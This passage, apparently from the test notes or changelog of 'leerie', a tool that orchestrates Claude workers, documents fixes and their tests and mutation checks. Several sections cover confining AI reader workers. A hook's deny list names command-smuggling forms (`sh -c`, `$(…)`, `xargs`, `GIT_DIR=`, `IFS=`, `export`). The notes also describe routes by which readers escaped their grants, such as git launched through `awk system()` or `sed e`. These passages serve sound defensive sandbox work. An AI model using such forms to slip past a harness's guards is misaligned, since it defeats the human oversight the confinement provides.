  `part_checks` type `test_id_diff`, gets `_test_outcome_note` in its
  falsifier payload (#614): existing tests' outcome is leerie's, the
  worker runs none of them, only its probe, and the held-out leads stay
  runnable. A mixed item's note names its test-outcome part, and the item
  gets no regression leads. A whole item gets
  the note with no hunks and no findings. A plain item's payload is byte
  for byte unchanged, the base-tree falsifier gets no note, and a
  `part_checks` entry naming no declared part types nothing.
  Mutation-checked: against origin/main's `leerie.py` 6 of the 7 new tests
  are red (the base-tree one holds there too); narrowing
  `_test_outcome_claim` to the whole item turns 2 red; dropping the note
  from `_falsifier_user_prompt` turns 2 red.
- The base check is the probe's, not the item's shape (#698): a mixed
  item's sample whose `item_span_quote` lies in its `test_id_diff` part
  (`_regression_probe`) is base-checked. One failing on the run's start
  too is not confirmed and keeps no saved probe; one passing there stays
  confirmed. A probe quoting the other part keeps no base check and stays
  confirmed. Real detection lists a mixed item whose regression probe's
  base check is unmeasured under "Needs human verification".
  `_regression_probe` is pinned on 10 cases (whitespace normalised, a
  sentence span the part does not contain is not the part's), and the
  mixed note asks a regression probe to quote its part's words.
  Against origin/main's `leerie.py` 13 of the 14 new tests are red (the
  other-part one holds there), and so is the edited #614 mixed test.
  Mutation-checked: deciding the base check by `_test_id_diff_item` again
  turns 3 red; the old `_set_regression_base_gap` filter turns 1 red.

## A restored regression is the one progress that pays for a break

`tests/test_redrive_restored_regressions.py` pins DESIGN §8 *Delivery
re-drive* rule 4 (#483): a re-drive group that restores regressions of
existing tests (cases measured failing in their base form on its start and
passing on its commit) is kept when every case it breaks, counted once by
id, is strictly fewer than those it restored; nothing else pays. The pure
rule runs through `_redrive_verdict`: no restore means any break is worse,
set-case fixes never pay, a held-back control break and a whole-file break
(the runner's `load_error` record, or a set or control file with no
per-case record) are worse whatever was restored, and a case id with no
file part (libtest, minitest) is a case. The keep and the rollback run
through the real `_run_delivery_redrive`, on the base-form World
(`tests/test_base_form_redrive.py`) and on `RealWorld` (real git, real
confined pytest, real B\*), with only `claude_p` and, where a pinned case is
judged, the contradiction judge (`_redrive_task_required`) stubbed:
- a case restored only when it failed on the group's start and its own id
  passed in a file that loaded; one an earlier group restored is not this
  group's;
- a group that may be kept runs its merge checks, closure and discovery and
  is never stopped at its near tests; a red merge check rolls it back;
- what a kept group broke is handed on: a pinned case as base-form work
  again (`reopened` when an earlier attempt had fixed it), a new failure or
  control as a pending control, a task-required case as one to change to
  what the item requires;
- a met execution-shaped item does not veto a break the restores paid for
  (`_delivery_ratchet` records it in `exec_flagged`, not `regressed`);
- a kept group records no probe contest and schedules no keep-both swing;
  rolled back by another rule, its reason names that rule and no break its
  restores paid for;
- an untouched file that stops loading, or a Go package that stops
  building, is never paid for.

Mutation-checked, each undone alone (tests turned red): the whole-file
rule without `load_errors` (4), the id-shape rule put back (5), no start
measurement (1), `reopened` ignored (1), the near stage not skipped (1),
discovery off for a restoring group (1), the ratchet regressing a paid-for
execution item (1), the kept task-required note (1), paid breaks named in a
rollback reason (2), and a keep-both swing scheduled for a kept group (1).

## Base-form work is what the run's latest measurement shows

`tests/test_base_form_work_latest_measurement.py` pins DESIGN §8 *Base-form
work is what the run's latest measurement shows* (#1009) through the real
`_run_delivery_redrive` on the base-form World
(`tests/test_base_form_redrive.py`), only the base-form measurement and
`claude_p` stubbed:
- a later pass, its record already holding `base_form_open`, merges the
  existing-behaviour check of the tree it starts from and hands its new case
  to a group;
- a round's base-form check that reads a pinned case `pre_existing` on its
  start has it measured against the run's base: failing there, it joins the
  open work and the next group is handed it as found (`base_form_joined`);
  failing on the base too, it joins nothing;
- the attempt budget is counted per case (`_redrive_base_form_tries`): a case
  that joins a spent file is offered as found, then on opus, then rides
  along, and rides along beside a live note of its own file;
- a merge that shows a fixed case failing again reopens it.

`tests/test_redrive_restored_regressions.py`'s
`test_a_break_past_its_files_budget_is_what_the_outcome_reads` pins the same
budget: the case a kept group broke again, after one attempt carried it,
gets its own escalated second before the outcome reads it.

Fail on origin/main before the fix (5 of 6; the base-red control
passes on both). Mutation-checked, each undone alone (tests turned red): the
every-pass merge put back to the first pass only (1), the round's
`pre_existing` cases never measured (1), the budget counted per file (2), and riding notes filtered by a live key again (1).

## A test run whose report records no test is no verdict

`tests/test_a_run_that_ran_no_test.py` (#559) runs on the same real path
(the `_world` / `_measure` harness of
`tests/test_runner_operands_never_bounded.py`) with a root `conftest.py` that
raises `SystemExit`: pytest exits 1 before collecting a test and writes no
report — a runner dying at start-up, as `npx` does when npm's own spawn of
vitest fails `E2BIG`. The record is `ran`, unmeasured, `passed` None,
`unmeasured_reason: no_test_ran`, with no failing IDs and no second report
run. Three controls on the same path stay as they were: a failing test and a
module that cannot be imported (a load error the report records) are
measured red with their IDs, a passing run is green. The readers: never
clean against a green or a red baseline, `_round_axis_regressions` reports
it after a green or a red pre ("ran no test after them") and not after an
unmeasured one, `_unmeasured_reason_text`, the residual and the
`BLT_RESULTS:` line name it, and the tree that ships records it in
`shipping_tests_gap` and `_unmeasured_on_shipping_tree`. An acceptance repair
that leaves no test running goes to its confirmation and is rolled back, and
the real confirmation reproduces such a suite (`{no_report, reproduced}`).
Measured after a failed install, the same run is the install's: `deps_failed`
beside the run's own reason, read as "the dependency install failed", and no
round regression. On origin/main ba2182b1 the file gives 5 failed, 4 passed —
the record measured red, `_conformance_clean` True against a red baseline, no
shipping gap, no confirmation, no reason beside `deps_failed` — the three
controls and the confirmation passing. Mutants: the retype in
`_read_axis_report` undone fails 4; the acceptance check reading only a
measured red fails 1; `_round_axis_regressions` back to launch failures only
fails 1; the reason text removed fails 2; `_axis_no_test_ran` reading a run
after a failed install fails 1.

## A heal replay is a run of its own state root, and only a worker's failure is a failed sample

`_replay_capture` builds a `_ReplayState` whose run directory is
`<tmp>/runs/replay` under its own `state_root` (the replay's temporary
directory), so `claude_p`'s `_checked_state_root` holds for it. Since #599
every replay raised `AttributeError` there, and `_replay_and_judge_sample`'s
`except Exception` turned each into an empty envelope: every baseline and
patched heal sample was judged failed, and no test saw it, since the heal
tests stub `_replay_capture`. The catch is now `(WorkerError,
subprocess.TimeoutExpired)`. `tests/test_replay_capture.py`:
`test_a_heal_sample_judges_the_replay_it_ran` drives the real
`_replay_and_judge_sample` and `_replay_capture` with only `_invoke` and the
judge stubbed, and asserts the judge was handed the replay's result as a
success; `test_a_failed_worker_is_a_failed_sample_a_defect_is_raised` asserts
a `WorkerError` is a failed sample with the captured response kept, and an
`AttributeError` propagates. `tests/test_phase_single_state.py`'s heal test
passed only because the replay crashed: its capture record now carries the
`user_content` `_capture_call` writes, and its stub fails a `_ReplayState`
spawn as a worker fails, asserting the replay ran first on its own state and
the judge then got the run's `State`. On origin/main fb736ef3
`test_replay_capture.py` gives 5 failed, 1 passed (#617). Mutants: the old
`<tmp>/replay-run` layout fails 6 of its 8 and 1 of
`test_payload_only_workers.py`; the broad catch restored fails 1.

## A falsifier's read of what the exercised code wrote is behaviour (#637)

`tests/test_delivery_detection.py::TestAReadOfWhatTheRunWrote` (4 tests) runs
the real `_falsifier_gates`: real git, and real pytest B\* runs through the
held-out sandbox emulator. Only the TS AST facts are stubbed, with a
`readFileSync("out/schema.ts")` read and a probe file that writes and execs
nothing itself. The repository's program writes `out/schema.ts` when called,
and the probe asserts on its content. The sample confirms with
`coupling == {"coupled": False, "reasons": []}`, and the pristine checkout
keeps neither the probe nor `out/`. Three controls on the same runs stay
coupled with their reason:
- a read of the tracked `gen.py`, which the runs did not write;
- the written read after a non-fresh copy;
- the written read when the probe file itself writes `out/schema.ts`.

`TestWrittenPolicy` (18 cases) pins which literals name the runs' output.
- Behaviour:
  - a whole-segment suffix;
  - a template's tail;
  - a rewritten tracked file;
  - a probe that only writes an input elsewhere and execs the program.
- Still counted:
  - a partial segment;
  - a basename that also names an unwritten tracked file (`index.ts` with
    `src/index.ts`);
  - a tail-less `${}.ts`;
  - a second literal that is not written;
  - an empty `written`;
  - a probe file that writes the read path (directly, or as a copy's
    destination);
  - a write whose target no literal names;
  - a shell text or copying tool anywhere in the file;
  - facts without `file_writes`/`file_execs`.

`TestCouplingPolicy::test_another_cases_copy_is_in_the_whole_files_facts`
(2 cases) runs the real facts script on a two-case TS probe. The `reads` case
reaches no copy, but the `copies` case puts `src/lib.ts` at the path `reads`
reads. The facts' `file_writes` carries it, and the read counts. Without
that case it is the run's output.

Four of `tests/test_sandbox_written_files.py`'s tests (it runs on any host)
pin the shim's `_written_files` over two plain directories standing in for
the overlay's layers:
- a new file and a rewritten one are listed;
- a copy-up with the lower's modification time, a link and a placed file
  are not;
- a regular file over a lower link is listed;
- the `WRITTEN_MAX` bound holds;
- `--written-fd` needs `--sandbox`.

`tests/test_landlock_isolation.py::test_the_files_the_run_wrote_come_out`
runs the real `--sandbox` (skipped where the host cannot build one). It
passed in the leerie image under the `leerie-container` profile, run by hand
without pytest. A `chmod`, a `touch -a`, an open for appending, a deletion,
a link and the placed probe leave only the created `gen/schema.ts` and the
rewritten `tree.txt` on the list, and the view on disk is unchanged.

Mutants:
- the R1 exemption disabled fails 8 of the 24 tests in the three classes
  above;
- `_coupling_probe_writes_none_of` always true fails 8;
- `_falsifier_gates` passing `written_into=None` fails the confirm test;
- the shim's modification-time comparison removed fails 1 of
  `test_sandbox_written_files.py`.

## A probe's read of generated output stays behaviour when the probe removes it (#847)

The issue's probes wrote fixtures to templated names, ran the program, which
wrote a file into a per-run directory inside the checkout, read that file
through a `const` declared in the case or a helper, and removed the directory
in their teardown. Each of the three was an R1 proxy.

`tests/test_landlock_isolation.py::test_a_file_the_run_made_and_removed_is_written`
runs the real `--sandbox` with `--written-fd` (skipped where the host cannot
build one; run in the leerie image with a mounted pytest). The run makes
`out-<pid>/nested/gen.ts` and `pkg/sites/run-<pid>/contract.ts` (inside a
directory the view has, so the overlay copies it up first) and removes both;
writes a file in the placed probe's directory, moves it and removes it;
removes a tree file; writes in its private `/tmp`; leaves `stays.ts`. The
list holds the two removed generated files, the placed directory's two names
and `stays.ts`, and not the removed tree file or the `/tmp` file; the view on
disk is unchanged. With origin/main's shim it fails (neither generated file is
listed).

`tests/test_sandbox_written_files.py` adds 4 tests (8 in the file):
- `_written_files(…, created)`: a made-and-removed file is listed once, a
  removed tree file, a placed file and a still-present file are not added;
- the `WRITTEN_MAX` bound covers the added files;
- `_fan_events` over records built as the kernel writes them, and
  `_created_paths`: nested new directories, a rename, a name outside the
  root and a name in a directory that was there before the watch;
- `_UpperWatch.drain`/`finish` over a pipe holding the records, passing an
  overflow record over.

`tests/test_delivery_detection.py`:
- `TestCouplingPolicy` adds 4 tests (5 cases) on a TS probe of the issue's
  shape, through the real facts script in the held-out sandbox and the real
  policy: a read through a `const` in a helper and one in the case are not
  coupled with the generated file among `written`; the same read with an
  empty `written` counts (`R1 readFileSync(..,out,probe-${},schema.ts)`); a
  `const` naming the tracked `src/lib.ts` counts; a fixture written to
  `${…}.ts` counts.
- `TestWrittenPolicy` adds 9 cases (27 in the class): a substitution inside a
  segment names text within it (`run-${}` names `run-7`, never `other`;
  `${}.ts` stays ambiguous with a tracked `.ts`), and a write target counts
  only where it may be the read (`${}-capture.json` and
  `fixtures/${}-${}.json` do not; `${}.ts`, `sche${}` and `out/${}` do).
- `TestAReadOfWhatTheRunWrote` adds 1 test (5 in the class): through the
  real `_falsifier_gates`, a sample whose only failed gate is `not_coupled`
  is logged with its reasons, and a confirmed one is not.

Mutants:
- the shim's added files dropped fails 2 of `test_sandbox_written_files.py`
  and the container test;
- the watch marked without `FAN_MOVED_TO` fails the container test (the
  copied-up directory's chain is lost);
- `litsIn` resolving only the file's and suites' declarations fails 5 of
  the 15 new `test_delivery_detection.py` tests;
- `_coupling_lit_tail` cutting at any segment holding `${}` fails 5 of them;
- the log removed fails 1.

## A reader of the run's change is told where the run started

The delivery judge and its enumerator read the commit the run ships and
judge the run's change, but their payload named no commit to compare
against, so they looked for one with `git log`, which discipline (1)
refuses them (#645). `tests/test_run_base_named_to_judges.py` drives the
real `_delivery_judge_unmet` over a real git tree (the run branch cut at one
commit, one more file committed on it) with only `claude_p` stubbed. Inside
the stub, in each reader's real working directory, it diffs the commit the
prompt's `RUN BASE` section names with the command the grant already holds
(`git diff --name-only <base>`) and asserts the result is exactly the run's
changed file, for the enumerator and the judge alike, with
`TREE_READER_TOOLS` unchanged and no `git log` in it. A run with no
`base_sha` names none, and `_run_base_section` states the three
`git diff` forms against the base. Against origin/main's `leerie.py` 2 of
the 3 tests are red; dropping the section from `_pack_prompt` turns 1 red.

## A base-tree reader's git names only the commits it is given

Discipline (1) was held only by the base-tree readers' grant, which
pre-approves and denies nothing: the CLI approves read-only git with no
grant, and `git show HEAD:**`'s wildcard matches a second `<ref>:<path>`
that leerie's reader hook then allowed in a loop or variable form (#656).
`tests/test_base_tree_git_refs.py` drives the real hook script with the
settings `_worker_guard` builds for `TREE_READER_TOOLS` (once two lists,
one since #961), a real PreToolUse event, in a real repository whose
branch `other` carries what HEAD does not: the issue's forms (`git log -1`,
`git show HEAD~1:<path>`, the wildcard's second argument, its loop and
variable forms), ranges, `--all`, `:/<text>`, `sh -c`, `$(…)`, `xargs`,
`GIT_DIR=` and `-C` are denied, a tree reader's `git grep`
and `git ls-files --with-tree` of another commit too; HEAD, the index, the
working tree and the prompts' loop forms stay readable, and git after a
`cd` out of the worker's tree is denied. A commit the call
names (`read_revisions`) is readable and opens no other. The call sites are
driven for real (`_delivery_judge_unmet`, `_ratchet_judge`, only
`claude_p` stubbed): the guard built from each call's own arguments lets
the delivery readers diff the run base and the ratchet its `pre_sha`, and
denies a branch the run never had. Against origin/main's `leerie.py` all
70 then written were red (`_worker_guard` takes no `read_revisions`), and
`test_git_show_head_grant.py::test_another_ref_is_denied` 2 of 2; with the
hook's deny disabled 45 of the 71 are red, with 2 in
`test_git_show_head_grant.py` and 7 in `test_reader_shell_grant.py`; with
only the leave-the-tree rule removed, its own test is red.

A plain statement is a shell variable, not git's environment (#873): a
delivery judge's `B=<run base>; git diff --stat $B` was refused as "git
with an environment assignment" because every assignment statement was
read as git's environment and only a lower-case name let through. In the
same file, through the same real hook: that form (and `BASE=`, `b=`) is
granted outright (`ALLOW`, not left to the CLI) for the commit the call
names, `B=other` still denied by its value; a setting that reaches git or
how bash runs it is denied with the new reason, whatever its name — a
prefix, `env -C`, `export` (before or after the assignment), `declare -x`,
`local -x`, `set -a`/`-ea`/`-o allexport`, an export inside `if … then`,
`source`, `IFS=`, `CDPATH=` (15 cases); and a name the hook's environment
holds is denied in either case while granted when it does not hold it.
`test_reader_shell_grant.py::test_the_readers_own_name_is_not_decided_by_case`
pins the grant's side: `F=` granted, `IFS=`, `CDPATH=`, `histchars=` and
`read HOME` left to the CLI. Against origin/main's `leerie.py` all 17 new
cases in `test_base_tree_git_refs.py` and the 1 in
`test_reader_shell_grant.py` are red; with `_base_tree_git_denial` back on
the over-read environment (no `environ=`) 5 tests in
`test_base_tree_git_refs.py` are red; with `_reader_own_name` back on
lower-case names 3 are red (2 in that file, 1 in `test_reader_shell_grant.py`).

## A base-tree reader's repository holds only the commits it is given

A git that a base-tree reader's granted program starts (`awk`'s `system()`
or a pipe in its program, GNU `sed`'s `e`) was read by no rule, and the
reader's tree and grant reached every branch of the run (#662).
`tests/test_base_tree_reader_repo.py` drives the real `claude_p` ->
`_invoke` -> Landlock shim with a stub `claude` that runs each command as
the CLI runs a Bash-tool command (through `CLAUDE_CODE_SHELL_PREFIX`), in a
worktree of a real run repository whose branch `other` holds a file HEAD
lacks. Not isolated (a developer host, CI), every git the reader starts
fails closed and no output names `other`'s commit or file; the converse
(`INSPECT_TOOLS`) reaches `other`, so the world is not empty. Direct tests
pin `_make_reader_repo` (no ref, `rev-list --all` is HEAD, `other`'s blob
absent, status of the tree clean), `_reader_commits` (a non-commit raises
`WorkerError`) and the grant (no read of the run repository or the user's
checkout, the overlay `(tree, view)`, `git_dir`, `ValueError` without a
checkout). `test_leeries_own_repository_is_not_read_by_a_reader` holds
leerie's install's repository (`_repo_store_dirs(ROOT)`) out of a reader's
reads and in an inspect worker's; a race test pins that a call arriving
while a cancelled holder's build still runs shares that build and finds its
repository in place. The isolated half (`real_heldout_sandbox`, skipped where the
host cannot isolate) asserts `awk`/`sed`/the CLI's own git print HEAD
alone, status is clean, `git diff --stat <base>` and `git show HEAD:<path>`
answer. `test_worker_confinement.py`'s I6 read test now uses an inspect
worker, and its tree-reader write test expects the reader's `git grep` to
fail there (no overlay without isolation).

## An unmet vote rests on a fact code checks

A judge that verified "these paths are left untouched" had no citation form
code checks, so its correct `met` was rejected as uncited and counted as an
unmet vote naming no failing part; and a `met: false` whose parts were all
`met` counted on its boolean (#669). `tests/test_unmet_vote_names_its_failing_part.py`
runs the real `_delivery_record`, `_delivery_judge_unmet` and
`_ratchet_judge` over a real git tree with a recorded own start, only
`claude_p` stubbed. The #669 item with an `UNCHANGED:<path>` cite is met; a
judge's own `git diff` in `RECORD` still verifies nothing; a change under
the path refutes the claim (rejected, the item stays unmet).
`test_the_citation_statuses` pins `_verify_unchanged_cite`'s values: a
bracketed directory is itself, not a glob class (`routes/[id]/` ok,
`routes/i/` found); a directory the run added is found; a path naming
nothing then or since, a `..` path and no own start are
`unchanged_unmeasured`, which leaves the part `not_inspected`, never an
unmet vote. A `met: false` over all-met parts is no unmet vote in the
judge or the ratchet; a part typed `unmet`, a met part the tree refutes
and a part left `not_inspected` keep their outcomes.
`test_unchecked_absence_no_verdict`'s exact pin of `_ABSENT_UNCHECKED`
now includes `unchanged_unmeasured`.

## An absence claim about the run's own lines is checked over the lines it added (#833)

#833: an item constraining the run's change ("the fix, its tests and
fixtures name nothing the report names") could be cited only as a
whole-tree `ABSENT:<dir>/`, which text already on the base refuted, so every
correct `met` was an unmet vote and the run ended unconverged.
`tests/test_added_absence_cite.py` runs the real `_delivery_record`,
`_verify_delivery_cite`, `_delivery_screen_sample` and `_delivery_judge_unmet`
over a real git tree whose own start names the report's names in a fixture
and a comment, only `claude_p` stubbed. The same regex and pathspec are
`absent_found` as `ABSENT` and `absent_ok` as `ABSENT_ADDED`. A line the run
added — a new file, a new line, a base line it edited that still carries the
name, a line added to a file it renamed — is `absent_found`; a file it only
moved, and a pathspec outside every added match, hold. A binary file's lines
are read as text, not skipped: one the run added or edited to carry the name
is `absent_found`, one only on the base is not. No own start is
`added_unmeasured` (the part `not_inspected`, re-asked, never an unmet vote);
a `(?i)` or empty regex is `bad_regex`. The #833 item cited as
`ABSENT_ADDED:src/` is met on one sample with no unmet vote; cited as
`ABSENT:src/` it stays unmet (the whole-tree form keeps its meaning), and a
name the run added keeps it unmet. `test_unchecked_absence_no_verdict`'s
exact pin of `_ABSENT_UNCHECKED` now includes `added_unmeasured`.

## An unmet item hands on its failing fact, never a met claim's prose (#768)

#768: in every sample the judge called each part met. Code decided a hunk
unmet on a confirmed defensive break. The confirmed item then reached the
re-drive with only a line number and the judge's affirming prose, so its
implementers changed nothing and the run ended unconverged.
`tests/test_unmet_vote_carries_its_failing_fact.py` runs the real
`_delivery_judge_unmet` over a real git tree (the
`tests/test_delivery_decisions.py` tree), with only `claude_p` stubbed.
- When the break check confirms, the item's `evidence` is exactly
  `defensive decision at m.py:6-6 (case ruled out by m.py:2-2): <reason>`,
  with none of the met prose. Its `unmet_parts` carry that break as
  `fails`, with every value pinned.
- When the check withdraws the break, nothing is unmet and no part is
  handed on.
- A part the judge itself typed unmet keeps the judge's evidence and has no
  `fails`.
- A met claim `_delivery_screen_sample` rejects (`part_uncited`) hands on
  `a met claim the check rejected (part_uncited): <prose>`.
- `_delivery_vote_evidence`'s rendering of several breaks, an empty
  `excluded` and an empty reason is pinned.

On origin/main 654d06387, 3 fail and 2 pass (the passing two are the
withdrawn-break and judge's-own-part controls). Undoing any one of three
pieces fails the confirmed-break test: `fails` on the decided part, its
copy in `_delivery_unmet_parts`, or the evidence helper's use.

## An axis command runs in the environment its merge check declares (#678)

`tests/test_axis_ci_env.py` (DESIGN §9 *An axis command runs in the
environment its merge check declares*) drives the real phase-4 steps over a
fixture repository whose workflow gives `python3 build.py` and the pytest
command the variable `APP_MODE`; the build "fails at config load" without it.
Only `claude_p` (the `ci_checks` worker), the broker and `resolve_blt` are
stubbed.

- `test_the_base_build_axis_runs_in_its_checks_environment`: discovery, the
  base-health baseline and the CI parity baseline in `phase_execute`'s order
  measure the base build and test axes green (`summary == "built"`, no
  failing IDs, no red axis), `axis_env` holds both axes' variables, CI parity's
  build gate is `plain`, and the worker ran once.
- `test_once_ci_parity_ran_the_base_build_axis_is_green`: the same through
  `_capture_ci_parity_baseline` and `_capture_conformance_baseline` alone,
  the only test that runs on origin/main without a new name: there it fails on
  the value, `(False, 'config: APP_MODE is missing')`, #678's shape.
- `test_a_later_measurement_and_a_failing_id_run_use_it_too`: a later commit's
  `_measure_axes` and a `_capture_failing_test_ids` run (the B* reruns' path)
  pass in the same environment.
- `test_without_a_matching_check_the_axis_runs_as_before`: the anti-vacuity
  partner — a CI that runs the build another way gives no environment, and
  the base build is red as before.
- `test_discovery_precedes_the_base_health_baseline`: the call order in
  `phase_execute` (structure, paired with the first test).
- `test_the_match_is_the_command_at_the_root_of_a_gating_check` (6 cases),
  `test_the_run_keeps_what_it_set_itself`,
  `test_the_environment_is_part_of_the_memo_key`: `_ci_command_env_map`,
  `_with_ci_env` and `_blt_memo_key` on values.
- `test_a_report_run_keeps_the_ci_value_of_a_variable_it_adds_to`: a CI that
  sets `PYTEST_ADDOPTS` (`-o python_functions=check_*`) for the test command
  keeps it under the report request's `--junitxml`, so the failing-ID run
  collects the `check_*` case; `test_the_report_request_composes_onto_the_base_environment`
  pins `_acceptance_report_spec(base_env=)` on values (review round 2: the
  request rebuilt the variable from the process's own and dropped the CI's).
- `test_a_failure_the_base_shares_is_shown_as_the_bases` and
  `test_a_failure_the_base_does_not_share_is_the_final_trees` (4 cases): the
  judge's record line from `_orchestrator_results_digest`.

Mutations: dropping the environment from `_measure_blt` fails 3 tests, from
`_capture_failing_test_ids` 1, the digest's base note 2, and running
discovery after the baseline 1; building the report request from the
process's environment instead of `base_env` 2.

## A command runs in the environment its merge check declares, whoever runs it (#708)

`tests/test_settle_exec_ci_env.py` (DESIGN §9 *A command runs in the
environment its merge check declares, whoever runs it*) reuses the #678
harness above (`tests/test_axis_ci_env.py`'s `env` fixture and `_phase4`):
the real discovery, base-health baseline and CI parity baseline, then the
real `_settle_by_execution` on the staging tree. Only `claude_p`, the broker
and `resolve_blt` are stubbed.

- `test_a_verify_argv_a_merge_check_runs_takes_its_environment`: the #708
  shape. CI parity runs `python3 build.py` green, and a `verify` argv that is
  the same words settles `pass`, rc 0, on its first run, its output `built`.
  On origin/main it is `fail`, rc 1, `config: APP_MODE is missing`.
- `test_between_discovery_and_the_baseline_it_reads_the_discovery`: with only
  discovery done (`ci_parity` has no `checks` yet) the same argv passes, read
  from `discovery.checks`.
- `test_a_scoped_form_of_an_axis_command_takes_the_axis_environment`: the
  pytest command plus a file operand, which no check runs, takes the tests
  axis's environment; the test it runs asserts the variable's value.
- `test_a_command_no_check_runs_keeps_the_process_environment`: the converse.
  In the same settle a script no check runs prints `APP_MODE=<unset>` beside
  a build that gets the variable.
- `test_the_lookup_is_exact_then_the_longest_axis_prefix` (4 cases) and
  `test_without_recorded_checks_nothing_is_looked_up`: `_ci_argv_env` on
  values: an exact check, an axis prefix, the longest of two axis prefixes,
  neither; provenance is read on the staging tree.

The first four fail on origin/main (the converse through its build half).
Mutation: dropping `env=` from the settle's `_run_contained` call
fails those four; the five lookup tests drive `_ci_argv_env` directly.

## A persisted accounting value is never read in a unit it was not charged in

`redrive_spent_sec` changed from each re-drive window's wall time to its
worker time in 0.113.48, and nothing recorded which rule a stored value was
charged under: a run started on 0.113.43 was resumed four times with
20,432 s of wall time read as worker time against the 14,400 s budget, and
its delivery re-drive stopped at once with unmet items open (#673).
`tests/test_accounting_rule_reconciled.py` drives the real `main()` on a
fresh run, rewrites its `state.json` to the shape an older release left, and
drives a real `resume` through `_run_phases`' resume branch, stopped at the
containment gate after the branch's state is saved. Pinned: a value from a
run any pre-0.113.48 release ran is dropped and the budget reads as left; an
unrecorded value from a run only 0.113.48+ releases ran is kept (and still
reads as spent); a recorded rule is read over the versions (the two disagree
in the test); a value recorded under another rule is dropped; a fresh run
records the rule. `_accounting_rule_charged` is pinned directly over
version histories (one pre-0.113.48 entry or one unparseable entry makes it
None) and over a record that does not name the key (the version history
decides). With the resume branch recording the rules without reconciling,
the wall-time and other-rule cases fail.

## The existing-behaviour record is saved before anything consumes it

`_check_existing_behaviour` wrote its record once, after the cause
classification, its questions and the task-contradiction judges had all run
on it: a rate-limit pause during the judges left nothing on disk, and the
resume measured the same commit again, about 40 minutes each time, replacing
the earlier record with one that disagreed (#709).
`tests/test_existing_behaviour_saved_before_consumers.py` drives the real
`_check_existing_behaviour`, `_base_form_regressions` (real git, a real
confined pytest, B*) and `_task_contradiction_verdict` on
`tests/test_task_contradiction_judge.py`'s World, a tree breaking one pinned
case in each of two test files, with only `claude_p` stubbed; the stop is the
real `RateLimitedExit`, and the resume reads `state.json` back from disk.
`test_a_pause_during_the_judges_keeps_the_measurement`: stopped at the second
judge call, the record on disk is of the measured tree with both cases
`changed` and the first verdict; the resume makes no second measurement and
one judge call, for the case with no verdict, and keeps the measured commit.
`test_a_pause_during_the_classification_resumes_it_on_the_saved_record`:
stopped inside `_base_form_classify`, the record on disk carries
`classify_pending: True`; the resume classifies it once, clears the flag (on
disk too), judges both cases, and never measures again, and a later call on
the same commit classifies nothing. On origin/main both fail (no
`existing_behaviour` on disk after the stop); with the store moved back after
the consumers, both fail the same way.

## A repair round's progress is recorded step by step, and a resume continues it (#706)

An acceptance repair round reached `state.json` only when it was settled, so
every stop after its worker finished (a rate-limit pause, a restart, a login
expiry) re-ran the worker on top of its own commit and re-measured
everything. `tests/test_acceptance_round_resume.py` drives the real
`_run_acceptance_gate` (real git, the real held-out evaluation, the real
delivery ratchet; only `claude_p` stubbed), stops the process with a
`BaseException` at one step, reloads `state.json` and runs the gate again.
Pinned: a stop in the round's evaluation does not re-run its worker, and the
round settles on the commit that worker left
(`test_a_stop_in_the_rounds_evaluation_does_not_rerun_its_worker`); a stop
after the merge checks calls neither the worker, the `gate-r1` evaluation,
`_near_rejection`, `_ratchet_exec` nor `_ci_round_regressions` again
(`test_a_stop_after_the_merge_checks_reuses_every_recorded_step`); a worker
that committed and then raised is not re-run and its error is recorded
(`test_a_worker_that_committed_then_failed_is_not_rerun`); a record HEAD no
longer matches runs the worker again
(`test_a_record_that_does_not_match_staging_redoes_the_round`). On
origin/main's `leerie.py` all four fail; with `_round_resume`'s match
disabled the first three fail, each on the worker being run again, and the
fourth passes.

## Every repository command leaves one record

DESIGN §14 *Every repository command leaves one record* (#717): the facts of
each command leerie ran — on which tree, with which install, for what, how it
ended — existed only where it was started, so a re-run on a tree already
measured could not be counted. `tests/test_command_record.py` (13 tests)
drives the real spawners (`_run_streaming`, `_run_confined_capture`,
`_ts_script_run`) on real git trees and reads `commands.ndjson` back: the
tree against `git rev-parse HEAD^{tree}`, the dirty flag read before the
command ran (an untracked file reads dirty, and the record never calls
`_fresh_status`, the rehash whose cost is the tree's size), the exit, a timeout, held-out placed files by SHA-256 (a link
is never read), reasons stacked outermost first through a task started
inside, `_forget_installs` leaving nothing stale, and the entry
(`_require_confinement`) naming the run so a second entry appends. The
needless-rerun question is pinned as a query over the records: one unasked
rerun found, a `confirm` rerun and a new commit not. Two rules over the
source: every call of `_run_streaming` / `_run_contained` /
`_run_confined_capture` outside the spawners lies inside a
`_command_purpose(...)` declaring a purpose, and `_confined_argv` is called
only by the recording spawners, the worker spawn and the entry's probes.
`tests/test_view_moves.py::test_a_command_records_the_install_its_view_holds`
drives the real `_measured_tree` twice: the record names the key the real
install recorded and `install_reused` false at the first tip, true once the
view moved with its install — and with the record's own git reads inside
the install's read watch (the first form of this change) the view never
moved: the reads became the install's inputs, and the test caught it.
Without the record call the streamed-command tests fail (6); without the
reason stacking and one purpose declaration, 4; with the reuse flag set
false, the view-moves test.

An install's own records named no install (#804): the recipe drops the
tree's install memos before its first entry runs, and a lookup by the
command's directory misses a `working_dir` entry anyway, so every `install`
record read `null/null` — the one run again over a moved view's kept install
included. `tests/test_view_moves.py::test_an_install_run_again_over_a_kept_install_records_it`
drives the real `_measured_tree` to a tip whose tracked listing differs
(a new file where no install entry looks, so the install key holds) with a
second install entry in `pkg/`: every recipe record at the second tip names
the key the following measurement names, `install_reused` true and
`rerun_reasons` `["kept_outputs"]`; the first tip's say `null`, false and
`["new_path"]` (#816: a first install at a path is one the design asks for).
`test_a_retried_install_says_why` runs a failing install twice under
`deps_install_retries`: the retry's records carry `install_retry`, the first
run's `new_path`.
`tests/test_command_record.py::test_a_synchronous_spawn_records_the_declared_install`
pins that `_ts_script_run`'s helper thread sees a `_command_install`
declaration. All three fail on the parent commit; without the declaration
around the recipe's spawn the kept-install test fails, without the context
copy the synchronous one, without the two reasons both view-moves tests.

A command's identity counts what it measures, and every designed repeat says
why (#816). On a finished run the report saw none of 80 held-out discovery
reruns (1,052 s) of one file on one tree with the same placed content — each
argv carried a report path leerie named after its label, and none declared
`discovery_repeat` — while it scored 41 first installs at 41 distinct paths,
which the design requires, as unasked. `tests/test_redundant_command_identity.py`
(4 tests) drives the real recorder and report: two real `_run_streaming` runs
whose argv differ only in a report path under the real `_measure_dir` form one
group under `"<leerie>"`, another file another command; two
`_test_db_argv`-shaped argvs under two labels share one identity, the database
URL included; the real held-out evaluation with real pytest records
`discovery_repeat` on each of its 3 discovery reruns, all asked, none unasked;
and the real `_ensure_worktree_deps` at two paths of one commit records
`new_path` on both, while a tree made again at an installed path on the same
